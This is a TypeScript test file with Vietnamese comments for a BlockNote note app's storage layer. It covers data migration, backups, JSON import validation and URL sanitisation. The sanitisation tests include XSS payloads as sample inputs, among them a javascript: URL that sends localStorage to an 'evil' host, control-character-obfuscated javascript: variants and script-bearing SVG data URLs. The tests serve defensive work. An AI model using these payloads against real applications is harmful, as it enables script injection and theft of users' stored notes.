  // Khoá TOÀN BỘ shape: type + props + content + children của cả 8 block.
  it('khoá đầy đủ shape của cả 8 block sau migrate (props, content, children)', () => {
    const migrated = migrate(fixtureV1(), 1);

    expect(migrated.pages[0].blocks).toEqual(EXPECTED_V2_BLOCKS);
  });

  // Assertion độc lập với shape: không một ký tự nội dung nào bị mất.
  it('không mất nội dung: text/code gốc của từng block còn nguyên trong content', () => {
    // Tiền đề cho phần markdown của kết luận: chuỗi markdown phải THỰC SỰ chứa cú
    // pháp (`# ` heading, `\n- ` list). Không có chúng thì assertion cuối vẫn chứng
    // minh được "không mất ký tự, `\n` được giữ", nhưng mất đúng một điều: rằng text
    // thô KHÔNG bị parse thành block khác (quyết định sync fallback).
    expect(V1_TEXT.markdown).toContain('# ');
    expect(V1_TEXT.markdown).toContain('\n- ');

    const migrated = migrate(fixtureV1(), 1);

    expect(migrated.pages[0].blocks.map(plainText)).toEqual([
      V1_TEXT.paragraph,
      V1_TEXT.heading,
      V1_TEXT.todo,
      V1_TEXT.bullet,
      V1_TEXT.quote,
      '', // divider không mang nội dung
      V1_TEXT.code,
      V1_TEXT.markdown,
    ]);
  });

  // Props đặc thù, tách riêng để mutation làm mất props nào thì đỏ đúng chỗ đó.
  it('giữ nguyên props đặc thù: heading.level, todo.checked, code.language', () => {
    const blocks = migrate(fixtureV1(), 1).pages[0].blocks;
    const propsOf = (id: string) =>
      (blocks.find((block) => block.id === id) as { props?: Record<string, unknown> } | undefined)
        ?.props;

    expect(propsOf('b2')).toMatchObject({ level: 2 });
    expect(propsOf('b3')).toMatchObject({ checked: true });
    expect(propsOf('b7')).toMatchObject({ language: 'typescript' });
  });

  // Chốt chặn cho WHY của cả feature: output của migrate phải dựng được thành document
  // BlockNote thật. Nếu type/props sai, `useCreateBlockNote` trong thân render của
  // `Editor.tsx` ném ngay — app không có ErrorBoundary → màn hình trắng, và reload vẫn
  // trắng vì localStorage vẫn giữ dữ liệu đó.
  //
  // GIỚI HẠN phải biết, đã đo bằng mutation: assertion `toMatchObject` dưới đây so
  // `editor.document` với chính output của migrate, nên nó TRÔI CÙNG CHIỀU với
  // `storage.ts` — bỏ `props.checked`/`children`/`props` trong migrate thì kỳ vọng thiếu
  // theo và nó vẫn XANH. Việc bắt "migrate quên sinh field" là của
  // `khoá đầy đủ shape` (so với hằng viết tay). Đổi lại, đây là chốt DUY NHẤT cho hai
  // thứ mà hằng viết tay không thấy được: `create()` không ném, và drift khi NÂNG PHIÊN
  // BẢN BlockNote (chính nó làm lộ `isToggleable` mới của heading ở 0.52).
  it('output của migrate dựng được editor BlockNote thật, không mất field nào', () => {
    const blocks = migrate(fixtureV1(), 1).pages[0].blocks;

    // Bản thân lời gọi này đã là assertion: `create` NÉM nếu gặp block type/shape mà
    // schema không dựng được — đúng ca gây màn hình trắng.
    const editor = BlockNoteEditor.create({ schema, initialContent: blocks });

    // `toMatchObject` chứ không phải `toEqual`: BlockNote TỰ ĐIỀN prop mặc định mà
    // migrate không đặt — đo được thật: `heading.props.isToggleable: false` (BlockNote
    // 0.52 thêm heading gập được). Chênh lệch lành tính, không mất dữ liệu. Điều bắt
    // buộc là MỌI field migrate sinh ra đều sống sót nguyên vẹn qua editor thật.
    expect(editor.document).toMatchObject(blocks);
    // Vế phải là NGUỒN v1 viết tay, KHÔNG phải `blocks.map(plainText)`: so với `blocks`
    // thì cả hai vế cùng phái sinh từ một output migrate → tautology. So với `V1_TEXT`
    // mới khoá được điều đáng khoá: nội dung gốc của người dùng sống sót qua CẢ hai
    // chặng migrate → editor thật.
    expect(editor.document.map(plainText)).toEqual([
      V1_TEXT.paragraph,
      V1_TEXT.heading,
      V1_TEXT.todo,
      V1_TEXT.bullet,
      V1_TEXT.quote,
      '', // divider không mang nội dung
      V1_TEXT.code,
      V1_TEXT.markdown,
    ]);
  });

  // Đường đi THẬT của dữ liệu người dùng là localStorage → loadState → migrate.
  it('cùng dữ liệu đó đi qua loadState cũng không mất nội dung', () => {
    localStorage.setItem(STORAGE_KEY, JSON.stringify(fixtureV1()));

    const loaded = loadState();

    expect(loaded.version).toBe(CURRENT_VERSION);
    expect(loaded.pages[0].blocks).toEqual(EXPECTED_V2_BLOCKS);
  });
});

describe('loadState tự động migrate dữ liệu cũ', () => {
  it('dữ liệu v1 trong localStorage được migrate sang v2 khi loadState', () => {
    localStorage.setItem(
      STORAGE_KEY,
      JSON.stringify({
        version: 1,
        pages: [
          { id: 'p1', title: 'Trang cũ', blocks: [{ id: 'b1', type: 'bulleted-list-item', text: 'Mục' }] },
        ],
        activePageId: 'p1',
      }),
    );

    const loaded = loadState();

    expect(loaded.version).toBe(CURRENT_VERSION);
    expect(loaded.pages[0].blocks[0].type).toBe('bulletListItem');
  });
});

describe('saveState — SaveResult', () => {
  it('trả { ok: true } khi ghi thành công', () => {
    expect(saveState({ version: CURRENT_VERSION, pages: [], activePageId: null })).toEqual({ ok: true });
  });

  it('trả { ok: false, reason: "future-version" } và KHÔNG ghi đè khi version tương lai', () => {
    localStorage.setItem(STORAGE_KEY, '"giu-nguyen"');
    const result = saveState({ version: CURRENT_VERSION + 1, pages: [], activePageId: null });
    expect(result).toEqual({ ok: false, reason: 'future-version' });
    expect(localStorage.getItem(STORAGE_KEY)).toBe('"giu-nguyen"');
  });

  it('trả { ok: false, reason: "quota" } khi setItem ném', () => {
    const original = Storage.prototype.setItem;
    Storage.prototype.setItem = () => {
      throw new DOMException('QuotaExceededError');
    };
    try {
      const result = saveState({ version: CURRENT_VERSION, pages: [], activePageId: null });
      expect(result).toEqual({ ok: false, reason: 'quota' });
    } finally {
      Storage.prototype.setItem = original;
    }
  });
});

describe('quarantine không sao lưu được → phiên chỉ-đọc', () => {
  it('backup ném → loadState trả readOnly, key chính KHÔNG bị đụng', () => {
    localStorage.setItem(STORAGE_KEY, 'không-phải-json{{{');
    const setItemSpy = vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
      throw new DOMException('vượt quota', 'QuotaExceededError');
    });
    const errorSpy = vi.spyOn(console, 'error').mockImplementation(() => {});
    try {
      const state = loadState();
      expect(state.readOnly).toBe(true);
      expect(state.pages).toEqual([]);
    } finally {
      setItemSpy.mockRestore();
      errorSpy.mockRestore();
    }
    expect(localStorage.getItem(STORAGE_KEY)).toBe('không-phải-json{{{');
  });

  it('backup THÀNH CÔNG → không có readOnly (đường phổ biến không đổi shape)', () => {
    localStorage.setItem(STORAGE_KEY, 'không-phải-json{{{');
    const errorSpy = vi.spyOn(console, 'error').mockImplementation(() => {});
    try {
      const state = loadState();
      expect(state.readOnly).toBeUndefined();
      expect(localStorage.getItem(STORAGE_BACKUP_KEY)).toBe('không-phải-json{{{');
    } finally {
      errorSpy.mockRestore();
    }
  });

  it('localStorage.getItem ném (storage bị chặn) → state mặc định CHỈ-ĐỌC, không throw', () => {
    const getItemSpy = vi.spyOn(Storage.prototype, 'getItem').mockImplementation(() => {
      throw new DOMException('bị chặn', 'SecurityError');
    });
    const errorSpy = vi.spyOn(console, 'error').mockImplementation(() => {});
    try {
      const state = loadState();
      expect(state.pages).toEqual([]);
      expect(state.version).toBe(CURRENT_VERSION);
      expect(state.readOnly).toBe(true);
    } finally {
      getItemSpy.mockRestore();
      errorSpy.mockRestore();
    }
  });
});

describe('URL bị chặn khi load → bản gốc phải được cứu, không mất im lặng', () => {
  const SVG = 'data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=';

  /** Bytes trên đĩa chứa đúng MỘT block ảnh mang URL sẽ bị chốt an toàn chặn. */
  function datDiaCoSvg(): string {
    const raw = JSON.stringify({
      version: CURRENT_VERSION,
      pages: [
        {
          id: 'p1',
          title: 'Có sơ đồ',
          blocks: [{ id: 'b1', type: 'image', props: { url: SVG }, content: [], children: [] }],
        },
      ],
      activePageId: 'p1',
    });
    localStorage.setItem(STORAGE_KEY, raw);
    return raw;
  }

  it('sao lưu NGUYÊN VĂN bytes gốc sang khoá :corrupt trước khi bản đã lược bị ghi đè', () => {
    const raw = datDiaCoSvg();
    const errorSpy = vi.spyOn(console, 'error').mockImplementation(() => {});
    try {
      const state = loadState();
      // Chốt chặn vẫn làm đúng việc của nó: URL không tới được href/src.
      expect(
        (state.pages[0].blocks[0] as unknown as { props: { url: string } }).props.url,
      ).toBe('');
      // …nhưng bytes gốc còn nguyên một chỗ để lấy lại.
      expect(localStorage.getItem(STORAGE_BACKUP_KEY)).toBe(raw);
      expect(state.urlBiChan).toBe(1);
      expect(state.readOnly).toBeUndefined();
    } finally {
      errorSpy.mockRestore();
    }
  });

  it('KHÔNG ghi đè bản sao đã có sẵn — khoá :corrupt chỉ có một khe', () => {
    datDiaCoSvg();
    localStorage.setItem(STORAGE_BACKUP_KEY, 'bản-cũ-người-dùng-chưa-kịp-cứu');
    const errorSpy = vi.spyOn(console, 'error').mockImplementation(() => {});
    try {
      const state = loadState();
      expect(localStorage.getItem(STORAGE_BACKUP_KEY)).toBe('bản-cũ-người-dùng-chưa-kịp-cứu');
      // Vẫn báo đã lược, và vẫn có đường lấy lại (khe đang giữ dữ liệu khác).
      expect(state.urlBiChan).toBe(1);
      expect(state.readOnly).toBeUndefined();
    } finally {
      errorSpy.mockRestore();
    }
  });

  it('sao lưu THẤT BẠI → phiên chỉ-đọc, để lần lưu kế tiếp không xoá mất bản gốc', () => {
    datDiaCoSvg();
    const setItemSpy = vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
      throw new DOMException('vượt quota', 'QuotaExceededError');
    });
    const errorSpy = vi.spyOn(console, 'error').mockImplementation(() => {});
    try {
      const state = loadState();
      expect(state.readOnly).toBe(true);
      expect(state.urlBiChan).toBe(1);
    } finally {
      setItemSpy.mockRestore();
      errorSpy.mockRestore();
    }
  });

  it('đường phổ biến (không có gì bị chặn) KHÔNG đụng khoá :corrupt và không đổi shape', () => {
    localStorage.setItem(
      STORAGE_KEY,
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [
          {
            id: 'p1',
            title: 'Ảnh thường',
            blocks: [
              {
                id: 'b1',
                type: 'image',
                props: { url: 'https://vi.dụ/anh.png' },
                content: [],
                children: [],
              },
            ],
          },
        ],
        activePageId: 'p1',
      }),
    );
    const state = loadState();
    expect(state.urlBiChan).toBeUndefined();
    expect(state.readOnly).toBeUndefined();
    expect(localStorage.getItem(STORAGE_BACKUP_KEY)).toBeNull();
  });

  it('bộ đếm nói về ĐÚNG lần load này, không cộng dồn qua các lần gọi', () => {
    datDiaCoSvg();
    const errorSpy = vi.spyOn(console, 'error').mockImplementation(() => {});
    try {
      expect(loadState().urlBiChan).toBe(1);
      expect(loadState().urlBiChan).toBe(1);
    } finally {
      errorSpy.mockRestore();
    }
  });
});

describe('corrupt backup helpers', () => {
  it('hasCorruptBackup phản ánh sự tồn tại của key :corrupt', () => {
    expect(hasCorruptBackup()).toBe(false)
    localStorage.setItem(STORAGE_BACKUP_KEY, '{hong')
    expect(hasCorruptBackup()).toBe(true)
    expect(readCorruptBackup()).toBe('{hong')
    clearCorruptBackup()
    expect(hasCorruptBackup()).toBe(false)
  })
})

describe('parseImportedState', () => {
  it('JSON hỏng → lỗi tiếng Việt, không ném', () => {
    const result = parseImportedState('{oops')
    expect(result.ok).toBe(false)
    if (!result.ok) expect(result.error).toContain('JSON')
  })

  it('thiếu mảng pages → lỗi định dạng', () => {
    const result = parseImportedState('{"version":2}')
    expect(result.ok).toBe(false)
  })

  // Đường nhập JSON đi qua normalizeState/migratePage —
  // nếu hai field parentId/icon không được giữ ở đây thì importIntoWorkspace không
  // bao giờ nhìn thấy chúng, backup nhập lại bị làm phẳng cây + mất icon.
  it('giữ parentId/icon qua normalize — backup nhập lại không mất cây', () => {
    const json = JSON.stringify({
      version: 2,
      activePageId: null,
      pages: [
        { id: 'r', title: 'Cha', icon: '📚', blocks: [] },
        { id: 'c', title: 'Con', parentId: 'r', blocks: [] },
      ],
    })
    const result = parseImportedState(json)
    expect(result.ok).toBe(true)
    if (!result.ok) return
    expect(result.state.pages[0].icon).toBe('📚')
    expect(result.state.pages[1].parentId).toBe('r')
  })

  it('version tương lai → từ chối', () => {
    const result = parseImportedState(JSON.stringify({ version: CURRENT_VERSION + 1, pages: [] }))
    expect(result.ok).toBe(false)
    if (!result.ok) expect(result.error).toContain('phiên bản dữ liệu mới hơn')
  })

  it('file v1 hợp lệ → migrate lên CURRENT_VERSION qua đúng đường chuẩn hoá', () => {
    // Fixture v1 lấy theo pattern các test migration sẵn có trong storage.test.ts
    const result = parseImportedState(JSON.stringify({ version: 1, pages: [{ id: 'a', title: 'x', blocks: [] }] }))
    expect(result.ok).toBe(true)
    if (result.ok) {
      expect(result.state.version).toBe(CURRENT_VERSION)
      expect(result.state.pages).toHaveLength(1)
    }
  })

  it('file do exportStateAsJson sinh ra import lại được (round-trip)', () => {
    const state = { version: CURRENT_VERSION, pages: [], activePageId: null }
    const result = parseImportedState(JSON.stringify(state, null, 2))
    expect(result.ok).toBe(true)
  })
})

describe('normalizeImportedBlocks', () => {
  it('block thiếu id/props được chuẩn hoá thành Block đầy đủ như đường loadState', () => {
    const blocks = normalizeImportedBlocks([{ type: 'paragraph', content: 'xin chào' }])
    expect(blocks).toHaveLength(1)
    expect(typeof blocks[0].id).toBe('string')
    expect(blocks[0].type).toBe('paragraph')
  })
})

// ---------------------------------------------------------------------------
// Bảo mật: đường NHẬP (JSON + Markdown) là nơi app nhận block do người khác soạn. Bốn block
// `file`/`image`/`video`/`audio` nằm trong `defaultBlockSpecs` nên
// `isKnownV2BlockType` cho `true` và `passThroughV2Block` cho chúng đi qua
// NGUYÊN REFERENCE — hàm chuẩn hoá duy nhất ở đó (`normalizeCustomSourceProps`)
// chỉ đụng `props.source` của mermaid/chart.
//
// Đã kiểm chứng trong node_modules, không suy đoán:
// `@blocknote/react/dist/blocknote-react.js` đặt `href: e.block.props.url`
// thẳng vào `<a>` cho cả 4 block (dòng 3662/3688/3788/3876). Package CÓ sẵn
// `sanitizeUrl` nhưng chỉ dùng cho đường `window.open`, KHÔNG áp cho `href`.
// Nghĩa là một file "backup" ai đó gửi tới, chứa
// `{"type":"file","props":{"url":"javascript:…","name":"Mở tài liệu"}}`,
// render ra một link trông vô hại; bấm vào là chạy script cùng origin.
//
// Chốt chặn nằm ở `isSafeBlockUrl` (src/lib/safeUrl.ts), gọi từ
// `normalizeUrlProp` trong storage.ts, nên MỘT chỗ sửa phủ cả JSON lẫn Markdown
// — cả hai đều đã đi qua `normalizeState`. Thẻ `prompt` dùng chung hàm đó cho
// `anh`/`anhMo` (promptModel.ts), xem `promptModel.test.ts`.
// ---------------------------------------------------------------------------
describe('chuẩn hoá scheme của props.url (chặn javascript: từ file nhập)', () => {
  /** Lấy `props.url` của block đầu tiên sau khi đi qua đường chuẩn hoá thật. */
  function urlAfterNormalize(url: unknown, type = 'file'): unknown {
    const blocks = normalizeImportedBlocks([
      { id: 'b1', type, props: { url, name: 'Mở tài liệu' }, children: [] },
    ])
    return (blocks[0] as unknown as { props: Record<string, unknown> }).props.url
  }

  it('javascript: bị vô hiệu hoá về chuỗi rỗng (block file)', () => {
    expect(urlAfterNormalize("javascript:fetch('https://evil/'+localStorage.getItem('x'))")).toBe('')
  })

  it.each(['image', 'video', 'audio'])('javascript: cũng bị chặn ở block %s', (type) => {
    expect(urlAfterNormalize('javascript:alert(1)', type)).toBe('')
  })

  // Trình duyệt tự lược tab/CR/LF/NUL khi phân giải href, nên các biến thể
  // "chèn ký tự điều khiển" chạy y hệt `javascript:` thuần — phải xét scheme
  // trên bản đã lược ký tự điều khiển, không phải trên chuỗi thô.
  it.each([
    ['viết hoa lẫn lộn', 'JaVaScRiPt:alert(1)'],
    ['có khoảng trắng đầu', '   javascript:alert(1)'],
    ['chèn tab giữa scheme', `java${String.fromCharCode(9)}script:alert(1)`],
    ['chèn xuống dòng giữa scheme', `java${String.fromCharCode(10)}script:alert(1)`],
    ['chèn ký tự NUL giữa scheme', `java${String.fromCharCode(0)}script:alert(1)`],
    ['vbscript:', 'vbscript:msgbox(1)'],
    ['data: không phải ảnh', 'data:text/html;base64,PHNjcmlwdD4='],
    ['data:image/svg+xml (SVG nhúng được <script>)', 'data:image/svg+xml;base64,PHN2Zz48c2NyaXB0Pg=='],
    ['svg với dấu + percent-encode', 'data:image/svg%2bxml,%3Csvg%3E'],
    ['image/svg trần (không +xml)', 'data:image/svg,%3Csvg%3E'],
  ])('%s → chuỗi rỗng', (_ten, url) => {
    expect(urlAfterNormalize(url)).toBe('')
  })

  it.each([
    ['https', 'https://example.com/tai-lieu.pdf'],
    ['http', 'http://example.com/a.png'],
    ['mailto', 'mailto:ai-do@example.com'],
    ['tương đối', '/tai-lieu/a.pdf'],
    ['tương đối có dấu hai chấm trong path', 'thu-muc/ten:la.pdf'],
    ['data:image', 'data:image/png;base64,iVBORw0KGgo='],
    ['rỗng (BlockNote coi là "chưa gắn file")', ''],
  ])('%s được giữ NGUYÊN VĂN', (_ten, url) => {
    expect(urlAfterNormalize(url)).toBe(url)
  })

  // SVG là tài liệu XML chạy được script, không phải ảnh raster: một
  // `data:image/svg+xml` đi thẳng vào `href` cho chạy script CÙNG ORIGIN, tức
  // đọc/ghi/gửi đi toàn bộ ghi chú. Các định dạng ảnh khác không có khả năng
  // đó nên vẫn được giữ (BlockNote dùng data: URL cho ảnh dán trực tiếp).
  it.each([
    ['viết hoa', 'DATA:IMAGE/SVG+XML,%3Csvg%3E'],
    ['không base64', 'data:image/svg+xml,%3Csvg onload=%22alert(1)%22%3E'],
  ])('svg+xml bị chặn kể cả biến thể %s', (_ten, url) => {
    expect(urlAfterNormalize(url)).toBe('')
  })

  it.each([
    ['png', 'data:image/png;base64,iVBORw0KGgo='],
    ['jpeg', 'data:image/jpeg;base64,/9j/4AAQ'],
    ['gif', 'data:image/gif;base64,R0lGODlh'],
    ['webp', 'data:image/webp;base64,UklGRg=='],
  ])('ảnh raster %s vẫn được giữ nguyên văn', (_ten, url) => {
    expect(urlAfterNormalize(url)).toBe(url)
  })

  it('url không phải string được để nguyên cho các lớp khác xử lý (không tự ý ép kiểu)', () => {
    expect(urlAfterNormalize(undefined)).toBeUndefined()
    expect(urlAfterNormalize(123)).toBe(123)
  })

  it('cũng chặn ở block LỒNG NHAU (children) — BlockNote dựng cả cây', () => {
    const blocks = normalizeImportedBlocks([
      {
        id: 'ngoai',
        type: 'paragraph',
        props: {},
        children: [{ id: 'trong', type: 'file', props: { url: 'javascript:alert(1)' }, children: [] }],
      },
    ])
    const child = (blocks[0] as unknown as { children: { props: Record<string, unknown> }[] }).children[0]
    expect(child.props.url).toBe('')
  })

  it('cùng chốt chặn đó phủ luôn đường nhập JSON (parseImportedState)', () => {
    const result = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [
          {
            id: 'p1',
            title: 'Backup của bạn',
            blocks: [
              { id: 'b1', type: 'file', props: { url: 'javascript:alert(1)', name: 'Mở tài liệu' }, children: [] },
            ],
          },
        ],
        activePageId: 'p1',
      }),
    )
    expect(result.ok).toBe(true)
    if (!result.ok) return
    const props = (result.state.pages[0].blocks[0] as unknown as { props: Record<string, unknown> }).props
    expect(props.url).toBe('')
    // Chỉ `url` bị vô hiệu hoá — phần còn lại của block không bị đụng tới.
    expect(props.name).toBe('Mở tài liệu')
  })

  it('và phủ luôn đường loadState (dữ liệu đã nằm sẵn trên đĩa từ lần nhập trước)', () => {
    localStorage.setItem(
      STORAGE_KEY,
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [
          {
            id: 'p1',
            title: 'x',
            blocks: [{ id: 'b1', type: 'image', props: { url: 'javascript:alert(1)' }, children: [] }],
          },
        ],
        activePageId: 'p1',
      }),
    )
    const loaded = loadState()
    const props = (loaded.pages[0].blocks[0] as unknown as { props: Record<string, unknown> }).props
    expect(props.url).toBe('')
  })

  it('block LÀNH LẶN (url an toàn) vẫn đi qua ĐÚNG reference cũ — không sinh object thừa', () => {
    // Giữ giao kèo đã ghi trong `passThroughV2Block`: không có gì cần sửa thì
    // trả về chính block đầu vào.
    const block = { id: 'b1', type: 'file', props: { url: 'https://example.com/a.pdf' }, children: [] }
    expect(migrateBlockV1ToV2(block)).toBe(block)
  })
})

// ---------------------------------------------------------------------------
// Hồi quy có thật, không phải phòng xa: `normalizeCustomSourceProps` từng khoá
// theo `APP_CUSTOM_BLOCK_TYPES`. Khi bốn block template được thêm vào danh sách
// đó — để `isKnownV2BlockType` công nhận chúng ở đường NHẬP — chúng rơi luôn vào
// hàm chuẩn hoá `source`, dù prop của chúng là `data` chứ không phải `source`.
// Hệ quả: mọi block lành lặn bị thay bằng object MỚI có thêm `source: ''`, một
// prop không tồn tại trong propSchema của nó, và giao kèo reference-identity của
// `passThroughV2Block` bị phá.
//
// Bug đó không lộ ra production vì BlockNote lược prop lạ trước khi ghi vào Yjs
// — một lớp che NGẦM ở tầng khác, không có gì bảo đảm. Test này khoá bất biến
// tại đúng tầng sinh ra lỗi.
// ---------------------------------------------------------------------------
describe('chuẩn hoá props chỉ đụng block CÓ prop `source`', () => {
  const BLOCK_DUNG_DATA = ['formQuestion', 'formSummary', 'quoteTable', 'progressTable'] as const

  it.each(BLOCK_DUNG_DATA)(
    '%s lành lặn đi qua ĐÚNG reference cũ, không bị tiêm `source`',
    (type) => {
      const block = { id: 'b1', type, props: { data: '{"key":"","prompt":""}' }, children: [] }
      expect(migrateBlockV1ToV2(block)).toBe(block)
    },
  )

  it('mermaid thiếu `source` VẪN được chuẩn hoá — bản vá không được làm mất tác dụng guard', () => {
    const block = { id: 'b1', type: 'mermaid', props: {}, children: [] }
    const ketQua = migrateBlockV1ToV2(block) as unknown as { props: Record<string, unknown> }

    expect(ketQua).not.toBe(block)
    expect(ketQua.props.source).toBe('')
  })
})

describe('parseImportedState — gác bất biến ở cửa ngõ không-tin-cậy (P4b)', () => {
  // WHY: đây là cửa ngõ KHÔNG-TIN-CẬY duy nhất của app (file người dùng chọn),
  // và DataSection gọi saveState NGAY sau replaceState (không debounce) — state
  // dị dạng đi qua đây là ghi thẳng xuống đĩa. Phán quyết "payload replaceState
  // phải hợp lệ" của ma trận chỉ đúng khi cửa này chặn trước.
  const trang = (id: string) => ({ id, title: `Trang ${id}`, blocks: [] })

  it('hai page trùng id → từ chối, error nêu id, KHÔNG tự sửa', () => {
    const json = JSON.stringify({ version: 2, pages: [trang('a'), trang('a')], activePageId: 'a' })
    const result = parseImportedState(json)
    expect(result.ok).toBe(false)
    if (!result.ok) expect(result.error).toMatch(/trùng.*"a"/)
  })

  it('activePageId trỏ trang không tồn tại → ép về null, vẫn ok (tự-sửa không mất dữ liệu)', () => {
    const json = JSON.stringify({ version: 2, pages: [trang('a')], activePageId: 'khong-co' })
    const result = parseImportedState(json)
    expect(result.ok).toBe(true)
    if (result.ok) expect(result.state.activePageId).toBeNull()
  })

  it('activePageId hợp lệ được giữ nguyên (vế ngược, chống ép-null-mọi-lúc)', () => {
    const json = JSON.stringify({ version: 2, pages: [trang('a')], activePageId: 'a' })
    const result = parseImportedState(json)
    expect(result.ok).toBe(true)
    if (result.ok) expect(result.state.activePageId).toBe('a')
  })
})

describe('categories qua parseImportedState', () => {
  it('giữ categories hợp lệ; entry hỏng và id trùng bị LOẠI (không từ chối cả file)', () => {
    const json = JSON.stringify({
      version: 2,
      pages: [],
      activePageId: null,
      categories: [
        { id: 'c1', name: 'Công việc', order: 1 },
        { id: 'c1', name: 'Trùng id — giữ entry đầu', order: 2 },
        { id: '', name: 'Thiếu id' },
        { name: 'Không id' },
        'không phải object',
        { id: 'c2', name: 'Cá nhân' }, // thiếu order → 0
      ],
    })
    const result = parseImportedState(json)
    expect(result.ok).toBe(true)
    if (result.ok) {
      expect(result.state.categories).toEqual([
        { id: 'c1', name: 'Công việc', order: 1 },
        { id: 'c2', name: 'Cá nhân', order: 0 },
      ])
    }
  })

  it('file không có categories → state không có trường categories (bản cũ hợp lệ)', () => {
    const result = parseImportedState(JSON.stringify({ version: 2, pages: [], activePageId: null }))
    expect(result.ok).toBe(true)
    if (result.ok) expect(result.state.categories).toBeUndefined()
  })

  it('migratePage giữ categoryId đúng kiểu, bỏ sai kiểu', () => {
    const json = JSON.stringify({
      version: 2,
      activePageId: null,
      pages: [
        { id: 'p1', title: 'A', blocks: [], categoryId: 'c9' },
        { id: 'p2', title: 'B', blocks: [], categoryId: 7 },
      ],
    })
    const result = parseImportedState(json)
    expect(result.ok).toBe(true)
    if (result.ok) {
      expect(result.state.pages[0].categoryId).toBe('c9')
      expect(result.state.pages[1].categoryId).toBeUndefined()
    }
  })
})

// Xuất JSON rồi nhập lại không được MẤT kiểu trình bày. `migratePage` là
// đường DUY NHẤT dữ liệu từ một file ngoài đi vào app, nên nó phải đọc được hai
// field mới — và phải khoan dung y hệt `icon`/`categoryId` ngay cạnh.
describe('migratePage đọc kiểu trình bày từ file nhập vào', () => {
  it('giữ layout doc và accent hợp lệ', () => {
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [{ id: 'p1', title: 'Đặc tả', blocks: [], layout: 'doc', accent: '#067647' }],
      }),
    )

    expect(state.ok).toBe(true)
    if (state.ok) {
      expect(state.state.pages[0].layout).toBe('doc')
      expect(state.state.pages[0].accent).toBe('#067647')
    }
  })

  it.each([
    ['note', 'chuỗi note — mặc định là VẮNG MẶT, không phải chuỗi'],
    ['DOC', 'chữ hoa: so khớp là ===, không nới lỏng'],
    [42, 'sai kiểu'],
  ] as const)('layout %p về mặc định (vắng mặt) — %s', (layout, _viSao) => {
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [{ id: 'p1', title: 'x', blocks: [], layout }],
      }),
    )

    expect(state.ok).toBe(true)
    if (state.ok) expect(state.state.pages[0].layout).toBeUndefined()
  })

  it.each(['khong-phai-mau', '#0676', '#0676477', 42])(
    'accent hỏng %p bị bỏ qua — chuỗi tuỳ ý KHÔNG được ghép vào CSS',
    (accent) => {
      const state = parseImportedState(
        JSON.stringify({
          version: CURRENT_VERSION,
          pages: [{ id: 'p1', title: 'x', blocks: [], accent }],
        }),
      )

      expect(state.ok).toBe(true)
      if (state.ok) expect(state.state.pages[0].accent).toBeUndefined()
    },
  )
})

// Cùng lỗ với layout/accent (cauHinhCot được thêm sau hai field kia):
// `migratePage` là đường DUY NHẤT dữ liệu từ một file ngoài đi vào app,
// nên xuất JSON rồi nhập lại một trang có luật tô màu mà thiếu field này ở
// đây là MẤT SẠCH LUẬT, im lặng — cùng lỗ với layout/accent ngay trên.
describe('migratePage đọc luật tô màu từ file nhập vào', () => {
  const luat = {
    cot: 'Hạn',
    phep: 'truocHomNay' as const,
    giaTri: '',
    giaTri2: '',
    mau: '#d92d20',
    to: 'nen' as const,
  }
  const cauHinhHopLe = JSON.stringify({ luat: [luat], luaChon: [] })

  it('giữ cauHinhCot hợp lệ', () => {
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [{ id: 'p1', title: 'Đặc tả', blocks: [], cauHinhCot: cauHinhHopLe }],
      }),
    )

    expect(state.ok).toBe(true)
    if (state.ok) expect(parseCauHinhCot(state.state.pages[0].cauHinhCot).luat).toHaveLength(1)
  })

  it('cauHinhCot sai kiểu (không phải string) → field vắng mặt, không ném', () => {
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [{ id: 'p1', title: 'x', blocks: [], cauHinhCot: 42 }],
      }),
    )

    expect(state.ok).toBe(true)
    if (state.ok) expect(state.state.pages[0].cauHinhCot).toBeUndefined()
  })

  it('cauHinhCot là JSON hỏng/rỗng → bị bỏ, không để lại chuỗi rác', () => {
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [{ id: 'p1', title: 'x', blocks: [], cauHinhCot: '{oops' }],
      }),
    )

    expect(state.ok).toBe(true)
    if (state.ok) expect(state.state.pages[0].cauHinhCot).toBeUndefined()
  })

  it('cauHinhCot vượt trần byte sau chuẩn hoá → bị bỏ, không ném, KHÔNG giữ bản vượt trần', () => {
    // File import không đi qua `setCauHinhCot` (cửa duy nhất kiểm trần byte
    // 4096 lúc GHI) nên nếu migratePage chỉ truyền thẳng chuỗi thô, một file
    // chỉnh tay/hỏng có thể nhét một cauHinhCot khổng lồ thẳng vào Y.Doc rồi
    // đi ra route công khai không auth — đúng thứ MAX_BYTE của
    // serializeCauHinhCot được sinh ra để chặn.
    const beo = JSON.stringify({
      luat: Array.from({ length: 20 }, () => ({ ...luat, cot: 'x'.repeat(64), giaTri: 'y'.repeat(64) })),
      luaChon: Array.from({ length: 20 }, () => ({
        cot: 'z'.repeat(64),
        luaChon: Array.from({ length: 20 }, () => 'w'.repeat(64)),
      })),
    })
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [{ id: 'p1', title: 'x', blocks: [], cauHinhCot: beo }],
      }),
    )

    expect(state.ok).toBe(true)
    if (state.ok) expect(state.state.pages[0].cauHinhCot).toBeUndefined()
  })
})

// Cùng lỗ MẤT DỮ LIỆU với layout/accent/cauHinhCot (hai describe ngay trên):
// `migratePage` là đường DUY NHẤT dữ liệu từ một file ngoài đi vào app, nên nó
// phải đọc được trangThaiBai + seo — khoan dung y hệt cauHinhCot ngay cạnh.
describe('migratePage đọc trangThaiBai + seo từ file nhập vào', () => {
  it('giữ trangThaiBai hợp lệ', () => {
    const state = parseImportedState(
      JSON.stringify({
        version: CURRENT_VERSION,
        pages: [{ id: 'p1', title: 'Đặc tả', blocks: [], trangThaiBai: 'dang_viet' }],
      }),
    )

    expect(state.ok).toBe(true)
    if (state.ok) expect(state.state.pages[0].trangThaiBai).toBe('dang_viet')
  })

  it.each([
